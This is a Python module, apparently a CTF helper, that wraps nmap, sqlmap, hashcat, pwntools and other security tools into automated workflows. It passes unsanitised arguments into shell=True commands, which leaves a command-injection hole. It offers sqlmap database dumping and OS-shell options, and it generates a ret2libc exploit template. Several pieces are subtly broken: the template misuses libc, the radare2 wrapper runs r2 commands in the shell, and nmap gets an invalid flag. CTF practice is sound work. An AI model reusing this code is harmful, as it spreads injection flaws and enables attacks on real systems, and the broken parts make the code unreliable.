#!/usr/bin/env python3
"""
CTF-Solver 工具集成模块
=====================
整合 55+ 安全工具，提供统一的 CTF 工作流

工具分类：
- 🏹 Recon (侦察)
- 🌐 Web (Web安全)
- ⚔️ Pwn (二进制漏洞)
- 🔐 Crypto (密码学)
- 🔍 Forensics (取证)
- 🔄 Reverse (逆向)
- 🎮 Misc (杂项)
- ☁️ Cloud (云安全)
- ⛓️ Blockchain (区块链)
"""

import asyncio
import base64
import hashlib
import json
import os
import re
import shlex
import socket
import subprocess
import tempfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

# ==================== 配置 ====================

TOOLS_DIR = Path(__file__).parent.parent / "tools"
WORKSPACE_DIR = Path(__file__).parent.parent / "workspaces"

@dataclass
class ToolResult:
    """工具执行结果"""
    success: bool
    output: str
    error: str = ""
    returncode: int = 0
    duration: float = 0.0
    files: List[str] = field(default_factory=list)

@dataclass
class Challenge:
    """CTF 题目"""
    name: str
    category: str
    difficulty: str
    target: str = ""
    port: int = 0
    url: str = ""
    flag_pattern: str = ""
    writeup: str = ""

# ==================== 工具基类 ====================

class BaseTool:
    """工具基类"""
    
    name: str = ""
    category: str = ""
    description: str = ""
    command: str = ""
    timeout: int = 300
    
    def __init__(self, workspace: Path = None):
        self.workspace = workspace or WORKSPACE_DIR
        self.workspace.mkdir(exist_ok=True)
    
    def run(self, *args, **kwargs) -> ToolResult:
        """执行工具"""
        raise NotImplementedError
    
    def parse_output(self, output: str) -> Dict[str, Any]:
        """解析输出"""
        return {"raw": output}
    
    def _execute(self, cmd: str, timeout: int = None) -> ToolResult:
        """通用命令执行"""
        start = datetime.now()
        timeout = timeout or self.timeout
        
        try:
            result = subprocess.run(
                cmd, shell=True, capture_output=True, text=True,
                timeout=timeout, cwd=str(self.workspace)
            )
            duration = (datetime.now() - start).total_seconds()
            
            return ToolResult(
                success=result.returncode == 0,
                output=result.stdout + result.stderr,
                returncode=result.returncode,
                duration=duration
            )
        except subprocess.TimeoutExpired:
            return ToolResult(
                success=False,
                output="",
                error=f"命令执行超时 ({timeout}s)",
                returncode=-1
            )
        except Exception as e:
            return ToolResult(
                success=False,
                output="",
                error=str(e)
            )
    
    def _execute_async(self, cmd: str, timeout: int = None) -> Tuple[asyncio.subprocess.Process, asyncio.Future]:
        """异步命令执行"""
        loop = asyncio.get_event_loop()
        future = loop.create_future()
        
        async def run():
            proc = await asyncio.create_subprocess_shell(
                cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
                cwd=str(self.workspace)
            )
            return proc
        
        return run(), future

# ==================== Recon 工具 ====================

class NmapTool(BaseTool):
    """Nmap 端口扫描工具"""
    
    name = "nmap"
    category = "recon"
    description = "端口扫描与服务发现"
    
    def run(
        self,
        target: str,
        scan_type: str = "-sV",
        ports: str = "",
        scripts: str = "",
        additional_args: str = "",
        output_format: str = "normal"
    ) -> ToolResult:
        """
        执行 Nmap 扫描
        
        Args:
            target: 目标 IP/域名
            scan_type: 扫描类型 (-sV, -sS, -sT, -A 等)
            ports: 端口范围 (如 "1-1000" 或 "80,443,8080")
            scripts: NSE 脚本 (如 "vuln,discovery")
            additional_args: 额外参数
            output_format: 输出格式 (normal, xml, json)
        """
        cmd_parts = ["nmap"]
        
        # 输出格式
        if output_format == "xml":
            output_file = self.workspace / f"nmap_{target.replace('.', '_')}.xml"
            cmd_parts.extend(["-oX", str(output_file)])
        elif output_format == "json":
            output_file = self.workspace / f"nmap_{target.replace('.', '_')}.json"
            cmd_parts.extend(["-oJ", str(output_file)])
        
        # 扫描类型
        cmd_parts.append(scan_type)
        
        # 端口
        if ports:
            cmd_parts.extend(["-p", ports])
        
        # 脚本
        if scripts:
            cmd_parts.extend(["--script", scripts])
        
        # 额外参数
        if additional_args:
            cmd_parts.append(additional_args)
        
        # 目标
        cmd_parts.append(target)
        
        result = self._execute(" ".join(cmd_parts), timeout=600)
        
        if output_format != "normal" and hasattr(result, 'files'):
            result.files = [str(output_file)]
        
        return result
    
    def parse_output(self, output: str) -> Dict[str, Any]:
        """解析 Nmap 输出"""
        parsed = {
            "hosts": [],
            "ports": [],
            "services": [],
            "os": None
        }
        
        # 解析主机
        for line in output.split('\n'):
            if 'Nmap scan report for' in line:
                match = re.search(r'(\d+\.\d+\.\d+\.\d+|[a-zA-Z0-9\.-]+)', line)
                if match:
                    parsed["hosts"].append(match.group(1))
            
            # 解析端口
            port_match = re.match(r'(\d+)/(tcp|udp)\s+(\w+)\s+(.*)', line)
            if port_match:
                port, proto, state, service = port_match.groups()
                parsed["ports"].append({
                    "port": int(port),
                    "protocol": proto,
                    "state": state,
                    "service": service.strip()
                })
        
        return parsed


class MasscanTool(BaseTool):
    """Masscan 高速端口扫描"""
    
    name = "masscan"
    category = "recon"
    description = "高速批量端口扫描"
    
    def run(self, target: str, ports: str = "1-10000", rate: int = 10000) -> ToolResult:
        """高速端口扫描"""
        output_file = self.workspace / f"masscan_{target.replace('.', '_')}.json"
        
        cmd = f"masscan {target} -p{ports} --rate={rate} -oJ {output_file}"
        result = self._execute(cmd, timeout=600)
        result.files = [str(output_file)]
        
        return result


class GobusterTool(BaseTool):
    """Gobuster 目录/文件枚举"""
    
    name = "gobuster"
    category = "recon"
    description = "目录和文件枚举"
    
    def run(
        self,
        url: str,
        wordlist: str = "/usr/share/wordlists/dirb/common.txt",
        extensions: str = "",
        threads: int = 50,
        mode: str = "dir"
    ) -> ToolResult:
        """
        目录/文件枚举
        
        Args:
            url: 目标 URL
            wordlist: 字典路径
            extensions: 文件扩展名 (如 "php,html,txt")
            threads: 线程数
            mode: 模式 (dir, dns, vhost, fuzz)
        """
        cmd = f"gobuster {mode} -u {url} -w {wordlist} -t {threads}"
        
        if extensions:
            cmd += f" -x {extensions}"
        
        result = self._execute(cmd, timeout=600)
        
        # 解析发现的内容
        found = re.findall(r'\/([^\s]+)\s+\[', result.output)
        if found:
            result.output += f"\n\n[+] 发现 {len(found)} 个路径:\n" + "\n".join(f"  /{p}" for p in found[:20])
        
        return result


class DirbTool(BaseTool):
    """DIRB 目录扫描"""
    
    name = "dirb"
    category = "recon"
    description = "Web 目录扫描"
    
    def run(self, url: str, wordlist: str = "", cookies: str = "") -> ToolResult:
        cmd = f"dirb {url}"
        
        if wordlist:
            cmd += f" {wordlist}"
        
        if cookies:
            cmd += f" -c '{cookies}'"
        
        return self._execute(cmd, timeout=600)


class Enum4linuxTool(BaseTool):
    """Enum4linux SMB 枚举"""
    
    name = "enum4linux"
    category = "recon"
    description = "SMB 协议枚举"
    
    def run(self, target: str, options: str = "-a") -> ToolResult:
        cmd = f"enum4linux {options} {target}"
        return self._execute(cmd, timeout=300)


# ==================== Web 工具 ====================

class SqlmapTool(BaseTool):
    """SQLMap SQL注入工具"""
    
    name = "sqlmap"
    category = "web"
    description = "自动化 SQL 注入检测与利用"
    
    def run(
        self,
        url: str,
        method: str = "GET",
        data: str = "",
        cookie: str = "",
        level: int = 1,
        risk: int = 1,
        batch: bool = True,
        dump: bool = False,
        os_shell: bool = False
    ) -> ToolResult:
        """
        SQL 注入检测
        
        Args:
            url: 目标 URL
            method: 请求方法 (GET/POST)
            data: POST 数据
            cookie: Cookie 头
            level: 检测级别 (1-5)
            risk: 风险级别 (1-3)
            batch: 自动化模式
            dump: 提取数据库数据
            os_shell: 获取 OS Shell
        """
        cmd = f"sqlmap -u '{url}' --level={level} --risk={risk}"
        
        if method.upper() == "POST" and data:
            cmd += f" --data='{data}'"
        
        if cookie:
            cmd += f" --cookie='{cookie}'"
        
        if batch:
            cmd += " --batch"
        
        if dump:
            cmd += " --dump"
        
        if os_shell:
            cmd += " --os-shell"
        
        result = self._execute(cmd, timeout=1200)
        
        # 检查是否发现注入点
        if "is vulnerable" in result.output.lower():
            result.output += "\n\n[!] 发现 SQL 注入漏洞!"
        
        if "Parameter:" in result.output:
            param = re.search(r"Parameter: (\w+)", result.output)
            if param:
                result.output += f"\n[+] 注入参数: {param.group(1)}"
        
        return result
    
    def get_databases(self, url: str) -> ToolResult:
        """获取数据库列表"""
        cmd = f"sqlmap -u '{url}' --batch --dbs"
        return self._execute(cmd)
    
    def get_tables(self, url: str, database: str) -> ToolResult:
        """获取表列表"""
        cmd = f"sqlmap -u '{url}' --batch -D {database} --tables"
        return self._execute(cmd)
    
    def dump_table(self, url: str, database: str, table: str) -> ToolResult:
        """导出表数据"""
        cmd = f"sqlmap -u '{url}' --batch -D {database} -T {table} --dump"
        return self._execute(cmd)


class NiktoTool(BaseTool):
    """Nikto Web 服务器扫描"""
    
    name = "nikto"
    category = "web"
    description = "Web 服务器漏洞扫描"
    
    def run(self, url: str, tuning: str = "", cookies: str = "") -> ToolResult:
        cmd = f"nikto -h {url}"
        
        if tuning:
            cmd += f" -T {tuning}"
        
        if cookies:
            cmd += f" --cookie {cookies}"
        
        return self._execute(cmd, timeout=600)


class WpscanTool(BaseTool):
    """WPScan WordPress 扫描"""
    
    name = "wpscan"
    category = "web"
    description = "WordPress 安全扫描"
    
    def run(
        self,
        url: str,
        enumerate: str = "vp",
        plugins: str = "",
        api_token: str = ""
    ) -> ToolResult:
        cmd = f"wpscan --url {url} --enumerate {enumerate}"
        
        if plugins:
            cmd += f" --plugins-detection {plugins}"
        
        if api_token:
            cmd += f" --api-token {api_token}"
        
        result = self._execute(cmd, timeout=600)
        return result


class FfufTool(BaseTool):
    """FFUF 模糊测试"""
    
    name = "ffuf"
    category = "web"
    description = "快速 Web 模糊测试"
    
    def run(
        self,
        url: str,
        wordlist: str,
       Extensions: str = "",
        threads: int = 40,
        timeout: int = 10
    ) -> ToolResult:
        cmd = f"ffuf -u {url}/FUZZ -w {wordlist} -t {threads}"
        
        if Extensions:
            cmd += f" -e {Extensions}"
        
        result = self._execute(cmd, timeout=600)
        
        # 解析结果
        matches = re.findall(r'\s+\d+\s+\d+\s+\d+\s+([^\s]+)', result.output)
        if matches:
            result.output += f"\n\n[+] 发现 {len(matches)} 个有效路径"
        
        return result


# ==================== Pwn 工具 ====================

class ChecksecTool(BaseTool):
    """Checksec 二进制安全检查"""
    
    name = "checksec"
    category = "pwn"
    description = "检查二进制安全保护"
    
    def run(self, binary_path: str) -> ToolResult:
        cmd = f"checksec --file={binary_path}"
        result = self._execute(cmd, timeout=30)
        
        # 解析安全特性
        protections = {
            "NX": "栈不可执行",
            "PIE": "地址随机化",
            "Canary": "栈保护",
            "RELRO": "RELRO 保护",
            "FORTIFY": "FORTIFY_SOURCE"
        }
        
        for name, desc in protections.items():
            if name in result.output:
                if "enabled" in result.output.lower():
                    result.output += f"\n[✓] {name}: {desc}"
                else:
                    result.output += f"\n[!] {name}: 未启用 ({desc})"
        
        return result


class ROPgadgetTool(BaseTool):
    """ROPgadget ROP Gadget 搜索"""
    
    name = "ROPgadget"
    category = "pwn"
    description = "搜索 ROP Gadget"
    
    def run(
        self,
        binary_path: str,
        only: str = "pop|ret",
        max_count: int = 50
    ) -> ToolResult:
        cmd = f"ROPgadget --binary {binary_path} --only '{only}' | head -{max_count}"
        result = self._execute(cmd, timeout=60)
        
        gadgets = result.output.strip().split('\n')
        result.output += f"\n\n[+] 共找到 {len(gadgets)} 个 Gadgets"
        
        return result


class PwntoolsHelper(BaseTool):
    """Pwntools 辅助脚本生成"""
    
    name = "pwntools"
    category = "pwn"
    description = "生成 Pwntools 利用脚本"
    
    def generate_exploit(
        self,
        target: str,
        port: int,
        libc: str = "",
        offset: int = 0
    ) -> str:
        """生成利用脚本"""
        script = f'''#!/usr/bin/env python3
"""Pwntools Exploit Script"""
from pwn import *

context.update(arch="amd64", os="linux")
r = remote("{target}", {port})

# 获取泄露地址
r.recvuntil("> ")
r.sendline("1")
leak = r.recvline()

# 计算偏移
libc_base = int(leak, 16) - {offset if offset else "LIBc_OFFSET"}
log.info(f"Libc base: {{hex(libc_base)}}")

# 构建 payload
payload = b"A" * 64  # 填充到 canary
payload += p64(0)    # canary (如果存在)
payload += b"B" * 8   # RBP
payload += p64(libc_base + libc.symbols["system"])  # system
payload += p64(0)     # return address
payload += p64(libc_base + next(libc.search(b"/bin/sh")))  # /bin/sh

r.recvuntil("> ")
r.sendline("2")
r.sendline(payload)

r.interactive()
'''
        return script


class OneGadgetTool(BaseTool):
    """OneGadget libc 利用"""
    
    name = "one_gadget"
    category = "pwn"
    description = "OneGadget 利用搜索"
    
    def run(self, libc_path: str) -> ToolResult:
        cmd = f"one_gadget {libc_path}"
        return self._execute(cmd, timeout=30)


# ==================== Crypto 工具 ====================

class RsaCtfTool(BaseTool):
    """RsaCtfTool RSA 攻击工具"""
    
    name = "rsactftool"
    category = "crypto"
    description = "RSA 密码学攻击工具"
    
    def run(
        self,
        n: str = "",
        e: int = 65537,
        c: str = "",
        publickey: str = "",
        privatekey: str = "",
        attack: str = "all"
    ) -> ToolResult:
        """
        RSA 攻击
        
        Args:
            n: 模数
            e: 公钥指数
            c: 密文
            publickey: 公钥文件路径
            privatekey: 私钥文件路径
            attack: 攻击类型 (wiener, boneh_durfee, fermat, all)
        """
        cmd = "python3 /opt/CTF-tools/RsaCtfTool/RsaCtfTool.py"
        
        if publickey:
            cmd += f" --publickey {publickey}"
        else:
            cmd += f" -n {n} -e {e}"
        
        if c:
            cmd += f" --uncipher {c}"
        
        if privatekey:
            cmd += f" --private"
        
        if attack:
            cmd += f" --attack {attack}"
        
        result = self._execute(cmd, timeout=600)
        return result


class HashcatTool(BaseTool):
    """Hashcat 密码破解"""
    
    name = "hashcat"
    category = "crypto"
    description = "GPU 加速密码破解"
    
    def run(
        self,
        hash_value: str,
        hash_type: int = 0,
        wordlist: str = "/usr/share/wordlists/rockyou.txt",
        rules: str = "",
        attack_mode: int = 0
    ) -> ToolResult:
        """
        密码破解
        
        Args:
            hash_value: Hash 值
            hash_type: Hash 类型 (0=MD5, 1000=NTLM, etc.)
            wordlist: 字典路径
            rules: 规则文件
            attack_mode: 攻击模式 (0=字典, 1=组合, 3=暴力)
        """
        hash_file = self.workspace / "hash.txt"
        hash_file.write_text(hash_value)
        
        cmd = f"hashcat -a {attack_mode} -m {hash_type} {hash_file} {wordlist}"
        
        if rules:
            cmd += f" -r {rules}"
        
        cmd += " --force"
        
        result = self._execute(cmd, timeout=600)
        
        # 获取破解结果
        if result.success:
            result2 = self._execute(f"hashcat -a 0 -m {hash_type} {hash_file} {wordlist} --show", timeout=60)
            result.output += "\n\n[+] 破解结果:\n" + result2.output
        
        return result


class JohnTool(BaseTool):
    """John the Ripper 密码破解"""
    
    name = "john"
    category = "crypto"
    description = "密码破解工具"
    
    def run(self, hash_file: str, wordlist: str = "") -> ToolResult:
        cmd = f"john --wordlist={wordlist or "default"} {hash_file}"
        return self._execute(cmd, timeout=600)
    
    def show(self, hash_file: str) -> ToolResult:
        cmd = f"john --show {hash_file}"
        return self._execute(cmd, timeout=30)


class SageMathTool(BaseTool):
    """SageMath 数学计算"""
    
    name = "sage"
    category = "crypto"
    description = "数学密码分析"
    
    def run_script(self, script: str) -> ToolResult:
        """执行 SageMath 脚本"""
        script_file = self.workspace / "sage_script.sage"
        script_file.write_text(script)
        
        cmd = f"sage {script_file}"
        result = self._execute(cmd, timeout=300)
        
        return result
    
    def rsa_decrypt(self, n: int, e: int, c: int) -> str:
        """RSA 解密"""
        script = f'''
n = {n}
e = {e}
c = {c}
p, q = factor(n)
d = inverse_mod(e, (p-1)*(q-1))
m = power_mod(c, d, n)
print(bytes.fromhex(hex(m)[2:]).decode())
'''
        result = self.run_script(script)
        return result.output


# ==================== Forensics 工具 ====================

class VolatilityTool(BaseTool):
    """Volatility 内存分析"""
    
    name = "volatility"
    category = "forensics"
    description = "内存取证分析"
    
    def run(
        self,
        memory_image: str,
        profile: str = "",
        plugin: str = "windows.info"
    ) -> ToolResult:
        cmd = f"vol -f {memory_image}"
        
        if profile:
            cmd += f" --profile={profile}"
        
        cmd += f" {plugin}"
        
        result = self._execute(cmd, timeout=300)
        return result
    
    def list_plugins(self) -> ToolResult:
        cmd = "vol -h | grep 'Plugin Name'"
        return self._execute(cmd)
    
    def windows_pslist(self, memory_image: str, profile: str = "") -> ToolResult:
        """列出进程"""
        return self.run(memory_image, profile, "windows.pslist")
    
    def windows_netscan(self, memory_image: str, profile: str = "") -> ToolResult:
        """网络连接扫描"""
        return self.run(memory_image, profile, "windows.netscan")
    
    def windows_malfind(self, memory_image: str, profile: str = "") -> ToolResult:
        """恶意软件检测"""
        return self.run(memory_image, profile, "windows.malfind")


class BinwalkTool(BaseTool):
    """Binwalk 文件分析"""
    
    name = "binwalk"
    category = "forensics"
    description = "二进制文件分析"
    
    def run(self, file_path: str, extract: bool = True) -> ToolResult:
        cmd = f"binwalk {file_path}"
        
        if extract:
            cmd += " -e"
        
        result = self._execute(cmd, timeout=120)
        
        # 提取签名
        signatures = re.findall(r'(\d+)\s+([\w]+)\s+(.*)', result.output)
        if signatures:
            result.output += "\n\n[+] 发现文件签名:\n"
            for sig in signatures[:20]:
                result.output += f"  0x{sig[0]}: {sig[1]} - {sig[2]}\n"
        
        return result


class ForemostTool(BaseTool):
    """Foremost 文件恢复"""
    
    name = "foremost"
    category = "forensics"
    description = "文件恢复与提取"
    
    def run(self, file_path: str, output_dir: str = "") -> ToolResult:
        if not output_dir:
            output_dir = str(self.workspace / "foremost_output")
        
        cmd = f"foremost -o {output_dir} {file_path}"
        result = self._execute(cmd, timeout=300)
        
        # 列出恢复的文件
        if Path(output_dir).exists():
            files = list(Path(output_dir).rglob("*"))
            result.output += f"\n\n[+] 恢复 {len(files)} 个文件"
        
        return result


class SteghideTool(BaseTool):
    """Steghide 隐写分析"""
    
    name = "steghide"
    category = "forensics"
    description = "隐写数据提取"
    
    def extract(self, file_path: str, password: str = "") -> ToolResult:
        cmd = f"steghide extract -sf {file_path}"
        
        if password:
            cmd += f" -p {password}"
        
        result = self._execute(cmd, timeout=60)
        return result
    
    def info(self, file_path: str) -> ToolResult:
        cmd = f"steghide info {file_path}"
        return self._execute(cmd)


class ExiftoolTool(BaseTool):
    """Exiftool 元数据提取"""
    
    name = "exiftool"
    category = "forensics"
    description = "文件元数据分析"
    
    def run(self, file_path: str) -> ToolResult:
        cmd = f"exiftool {file_path}"
        return self._execute(cmd)


# ==================== Reverse 工具 ====================

class Radare2Tool(BaseTool):
    """Radare2 逆向分析"""
    
    name = "radare2"
    category = "reverse"
    description = "逆向工程框架"
    
    def analyze(self, binary_path: str) -> ToolResult:
        """分析二进制"""
        cmd = f"rabin2 -A {binary_path}"
        return self._execute(cmd)
    
    def functions(self, binary_path: str) -> ToolResult:
        """列出函数"""
        cmd = f"afl {binary_path}"
        return self._execute(cmd)
    
    def strings(self, binary_path: str) -> ToolResult:
        """提取字符串"""
        cmd = f"rabin2 -z {binary_path}"
        return self._execute(cmd)
    
    def disasm_function(self, binary_path: str, function: str) -> ToolResult:
        """反汇编函数"""
        cmd = f"pdf {binary_path} @ {function}"
        return self._execute(cmd)


class GhidraHelper(BaseTool):
    """Ghidra 辅助脚本"""
    
    name = "ghidra"
    category = "reverse"
    description = "Ghidra 分析辅助"
    
    def generate_headless(self, project_name: str, binary_path: str) -> str:
        """生成 headless 分析脚本"""
        script = f'''
#!/bin/bash
analyzeHeadless {project_name} -import {binary_path} \\
  -scriptPath /opt/ghidra/scripts \\
  -postScript AutoAnalysis.java
'''
        return script


class ObjdumpTool(BaseTool):
    """Objdump 反汇编"""
    
    name = "objdump"
    category = "reverse"
    description = "反汇编工具"
    
    def disassemble(self, binary_path: str, arch: str = "x86") -> ToolResult:
        cmd = f"objdump -d {binary_path}"
        return self._execute(cmd)


# ==================== Misc 工具 ====================

class CyberchefTool(BaseTool):
    """CyberChef 编码转换 (本地实现)"""
    
    name = "cyberchef"
    category = "misc"
    description = "多编码解码工具"
    
    def base64_decode(self, data: str) -> str:
        try:
            return base64.b64decode(data).decode('utf-8', errors='replace')
        except:
            return "解码失败"
    
    def base64_encode(self, data: str) -> str:
        return base64.b64encode(data.encode()).decode()
    
    def hex_decode(self, data: str) -> str:
        try:
            hex_clean = data.replace('0x', '').replace('\\x', '')
            return bytes.fromhex(hex_clean).decode('utf-8', errors='replace')
        except:
            return "Hex 解码失败"
    
    def hex_encode(self, data: str) -> str:
        return data.encode().hex()
    
    def url_decode(self, data: str) -> str:
        import urllib.parse
        return urllib.parse.unquote(data)
    
    def url_encode(self, data: str) -> str:
        import urllib.parse
        return urllib.parse.quote(data)
    
    def rot13(self, data: str) -> str:
        return data.translate(str.maketrans(
            'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
            'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm'
        ))
    
    def html_decode(self, data: str) -> str:
        import html
        return html.unescape(data)
    
    def xor(self, data: str, key: str) -> str:
        result = []
        for i, c in enumerate(data):
            k = key[i % len(key)]
            result.append(chr(ord(c) ^ ord(k)))
        return ''.join(result)


class QRCodeTool(BaseTool):
    """二维码工具"""
    
    name = "qrcode"
    category = "misc"
    description = "二维码处理"
    
    def decode_image(self, image_path: str) -> ToolResult:
        cmd = f"zbarimg {image_path}"
        return self._execute(cmd)
    
    def encode(self, data: str, output: str = "") -> ToolResult:
        if not output:
            output = str(self.workspace / "qrcode.png")
        cmd = f"qrencode -o {output} '{data}'"
        return self._execute(cmd)


# ==================== 工具管理器 ====================

class CTFToolManager:
    """CTF 工具管理器"""
    
    def __init__(self, workspace: Path = None):
        self.workspace = workspace or WORKSPACE_DIR
        self.workspace.mkdir(exist_ok=True)
        
        # 初始化所有工具
        self.tools = {
            # Recon
            "nmap": NmapTool(self.workspace),
            "masscan": MasscanTool(self.workspace),
            "gobuster": GobusterTool(self.workspace),
            "dirb": DirbTool(self.workspace),
            "enum4linux": Enum4linuxTool(self.workspace),
            
            # Web
            "sqlmap": SqlmapTool(self.workspace),
            "nikto": NiktoTool(self.workspace),
            "wpscan": WpscanTool(self.workspace),
            "ffuf": FfufTool(self.workspace),
            
            # Pwn
            "checksec": ChecksecTool(self.workspace),
            "ropgadget": ROPgadgetTool(self.workspace),
            "pwntools": PwntoolsHelper(self.workspace),
            "one_gadget": OneGadgetTool(self.workspace),
            
            # Crypto
            "rsactftool": RsaCtfTool(self.workspace),
            "hashcat": HashcatTool(self.workspace),
            "john": JohnTool(self.workspace),
            "sage": SageMathTool(self.workspace),
            
            # Forensics
            "volatility": VolatilityTool(self.workspace),
            "binwalk": BinwalkTool(self.workspace),
            "foremost": ForemostTool(self.workspace),
            "steghide": SteghideTool(self.workspace),
            "exiftool": ExiftoolTool(self.workspace),
            
            # Reverse
            "radare2": Radare2Tool(self.workspace),
            "ghidra": GhidraHelper(self.workspace),
            "objdump": ObjdumpTool(self.workspace),
            
            # Misc
            "cyberchef": CyberchefTool(self.workspace),
            "qrcode": QRCodeTool(self.workspace),
        }
    
    def get_tool(self, name: str) -> Optional[BaseTool]:
        """获取工具实例"""
        return self.tools.get(name.lower())
    
    def list_tools(self, category: str = "") -> List[Dict]:
        """列出工具"""
        tools = []
        for name, tool in self.tools.items():
            if not category or tool.category == category:
                tools.append({
                    "name": tool.name,
                    "category": tool.category,
                    "description": tool.description
                })
        return tools
    
    def run_tool(self, name: str, **kwargs) -> ToolResult:
        """运行工具"""
        tool = self.get_tool(name)
        if not tool:
            return ToolResult(False, "", f"工具不存在: {name}")
        
        try:
            return tool.run(**kwargs)
        except Exception as e:
            return ToolResult(False, "", str(e))


# ==================== 自动化工作流 ====================

class CTFWorkflow:
    """CTF 自动化工作流"""
    
    def __init__(self, workspace: Path = None):
        self.manager = CTFToolManager(workspace)
    
    def web_recon(self, target: str) -> Dict[str, Any]:
        """Web 目标侦察流程"""
        results = {
            "target": target,
            "timestamp": datetime.now().isoformat(),
            "ports": [],
            "directories": [],
            "vulnerabilities": []
        }
        
        # 端口扫描
        nmap = self.manager.get_tool("nmap")
        scan_result = nmap.run(target, scan_type="-sV")
        parsed = nmap.parse_output(scan_result.output)
        results["ports"] = parsed["ports"]
        
        # 目录枚举
        gobuster = self.manager.get_tool("gobuster")
        dir_result = gobuster.run(f"http://{target}")
        results["directories"] = re.findall(r'/([^\s/]+)', dir_result.output)
        
        # 漏洞扫描
        nikto = self.manager.get_tool("nikto")
        vuln_result = nikto.run(f"http://{target}")
        results["vulnerabilities"] = re.findall(r'.*\+.*', vuln_result.output)
        
        return results
    
    def pwn_analysis(self, binary_path: str) -> Dict[str, Any]:
        """Pwn 题目分析流程"""
        results = {
            "binary": binary_path,
            "protections": {},
            "gadgets": [],
            "functions": [],
            "strings": []
        }
        
        # 安全检查
        checksec = self.manager.get_tool("checksec")
        result = checksec.run(binary_path)
        results["protections"] = checksec.parse_output(result.output)
        
        # ROP Gadgets
        rop = self.manager.get_tool("ropgadget")
        gadget_result = rop.run(binary_path)
        results["gadgets"] = gadget_result.output.split('\n')[:50]
        
        # 函数列表
        radare = self.manager.get_tool("radare2")
        func_result = radare.functions(binary_path)
        results["functions"] = func_result.output.split('\n')[:30]
        
        # 字符串
        str_result = radare.strings(binary_path)
        results["strings"] = re.findall(r'0x[0-9a-f]+\s+(.*)', str_result.output)
        
        return results
    
    def forensics_analysis(self, file_path: str) -> Dict[str, Any]:
        """取证分析流程"""
        results = {
            "file": file_path,
            "signatures": [],
            "extracted": [],
            "metadata": {}
        }
        
        # 文件签名
        binwalk = self.manager.get_tool("binwalk")
        sig_result = binwalk.run(file_path, extract=True)
        results["signatures"] = re.findall(r'(\d+)\s+([\w]+)', sig_result.output)
        
        # 元数据
        exiftool = self.manager.get_tool("exiftool")
        meta_result = exiftool.run(file_path)
        results["metadata"] = meta_result.output
        
        return results


# ==================== 主程序 ====================

if __name__ == "__main__":
    import argparse
    
    parser = argparse.ArgumentParser(description="CTF-Tools Manager")
    parser.add_argument("--tool", "-t", help="工具名称")
    parser.add_argument("--list", "-l", action="store_true", help="列出所有工具")
    parser.add_argument("--category", "-c", help="按分类列出")
    args = parser.parse_args()
    
    manager = CTFToolManager()
    
    if args.list:
        for tool in manager.list_tools(args.category):
            print(f"{tool['category']:12} | {tool['name']:15} | {tool['description']}")
    
    elif args.tool:
        result = manager.run_tool(args.tool)
        print(result.output if result.success else f"Error: {result.error}")
    
    else:
        parser.print_help()
